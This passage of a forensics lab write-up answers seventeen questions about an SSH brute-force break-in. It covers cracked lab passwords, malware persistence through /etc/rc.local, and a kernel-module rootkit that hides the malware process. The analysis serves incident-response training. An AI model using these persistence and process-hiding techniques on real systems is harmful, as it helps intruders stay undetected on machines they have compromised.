- 5. **Diffie-Hellman Group Exchange Init**: The client calculates and sends its public Diffie-Hellman value to the server.
- 6. **Diffie-Hellman Group Exchange Reply, New Keys**: The server sends back the server's public value along with the host key and authentication signature. This allows both parties to calculate the shared symmetric key (Session Key).
- 7. **New Keys**: The message "New Keys" is broadcast. From this point onward, all subsequent packets will be encrypted.
## Q1 What service did the attacker use to gain access to the system?
The attacker use ssh to gain access to the system
![image](https://hackmd.io/_uploads/H1rQvXxvfx.png)
## Q2 What attack type was used to gain access to the system?(one word)
The attacker try to make a large number of attempts in a short timeframe
![image](https://hackmd.io/_uploads/S1OJtQlDMe.png)
>bruteforce
## Q3 What was the tool the attacker possibly used to perform this attack?
I search  the common tool can be used to perform this bruteforce attack on the internet and the answer is
> hydra
## Q4 How many failed attempts were there?
I filter ssh protocol in Zui
![image](https://hackmd.io/_uploads/SyT8XNxPfl.png)
There are 2 auth success rows from 54 rows so the answer is 
>52
## Q5 What credentials (username:password) were used to gain access? Refer to shadow.log and sudoers.log.
First, I check sudoers.log file to see what members of the admin group  may gain root privileges
![image](https://hackmd.io/_uploads/B1Xpw4gwfx.png)
then I use john the ripper to crack the hash password in shadow.log file
![image](https://hackmd.io/_uploads/S1kvdNewzg.png)
> manager:forgot
## Q6 What other credentials (username:password) could have been used to gain access also have SUDO privileges? Refer to shadow.log and sudoers.log.
user sean  also have SUDO privileges
![image](https://hackmd.io/_uploads/SyDad4lvMg.png)
>sean:spectre
## Q7 What is the tool used to download malicious files on the system?
I filter GET method packet in HTTP and follow the stream
![image](https://hackmd.io/_uploads/HynOFVgvzg.png)
>wget 
## Q8 How many files the attacker download to perform malware installation?
I filter http protocol, there are 3 file downloaded to perform malware installation
![image](https://hackmd.io/_uploads/BydR9VxPzl.png)
>3
## Q9 What is the main malware MD5 hash?
the main malware is application/x-executable file which name is d/1
![image](https://hackmd.io/_uploads/ByfDjEePzx.png)
I export that file and count md5sum
![image](https://hackmd.io/_uploads/Syi9sVxDMx.png)
>772b620736b760c1d736b1e6ba2f885b
## Q10 What file has the script modified so the malware will start upon reboot?
![image](https://hackmd.io/_uploads/ByEQ3Nxwfl.png)
>/etc/rc.local
## Q11 Where did the malware keep local files?
![image](https://hackmd.io/_uploads/Sy-onEevfx.png)
>/var/mail/
## Q12 What is missing from ps.log?
In the ps.log file it doesn't /var/mail/mail because `nohup /var/mail/mail > /dev/null 2>&1&` used to launch a process running in the background and keep that process running even when the user logs out or closes the terminal.
![image](https://hackmd.io/_uploads/S1SsTNgDfe.png)
## Q13 What is the main file that used to remove this information from ps.log?
The mechanism of hiding information in ps.log:
- **Loading the Module into the Kernel**: According to the script in the source code, file 2 is renamed to sysmod.ko and placed in the kernel's module directory (/lib/modules/uname -r/sysmod.ko). Then, the commands `depmod -a`, writing the name into /etc/modules, and `modprobe sysmod` load this module to run directly with the operating system kernel.
- **System Call Hooking**: When running inside the kernel, sysmod.ko will hijack or modify the system functions that manage the process list (like sys_getdents or the way the system reads the /proc directory).
- **Hiding Processes**: When the `ps aux` command is executed to extract the process list into ps.log, this rootkit automatically filters out and removes information about the /var/mail/mail process from the returned results. Therefore, even though the hidden process is still running in the background using nohup, it completely disappears from the list in ps.log.
![image](https://hackmd.io/_uploads/r1Aq1SxvMe.png)
## Q14 Inside the Main function, what is the function that causes requests to those servers?
this file is packed to avoid being detected by Anti-Virus software
![image](https://hackmd.io/_uploads/HJkoWHevfe.png)
I unpacked the file with upx tool
![image](https://hackmd.io/_uploads/Syz8zBlDGx.png)
Then, I use IDA pro to analyze, I search for the main function
![image](https://hackmd.io/_uploads/H1z2MBlDMl.png)
then I combine it to Pseudocode and the answer is 
![image](https://hackmd.io/_uploads/SJGG7HxvGl.png)
## Q15 One of the IP's the malware contacted starts with 17. Provide the full IP.
I look for addr variable in main function
![image](https://hackmd.io/_uploads/SJ1kVrxwGe.png)
it demonstrates
![image](https://hackmd.io/_uploads/rkXgNrgwMl.png)
## Q16 How many files the malware requested from external servers?
the bmp file is the answer
![image](https://hackmd.io/_uploads/ryRoNSevMl.png)
## Q17 What are the commands that the malware was receiving from attacker servers? Format: comma-separated in alphabetical order
the answer is in processMessage function
![image](https://hackmd.io/_uploads/HJScOHgvze.png)
I convert the value from decimal to hex
![image](https://hackmd.io/_uploads/BJjiOrgDfx.png)
![image](https://hackmd.io/_uploads/ryl6_HgPGl.png)
![image](https://hackmd.io/_uploads/S1CaOBgvMg.png)
![image](https://hackmd.io/_uploads/BkN0dHxvfl.png)
>NOP,RUN
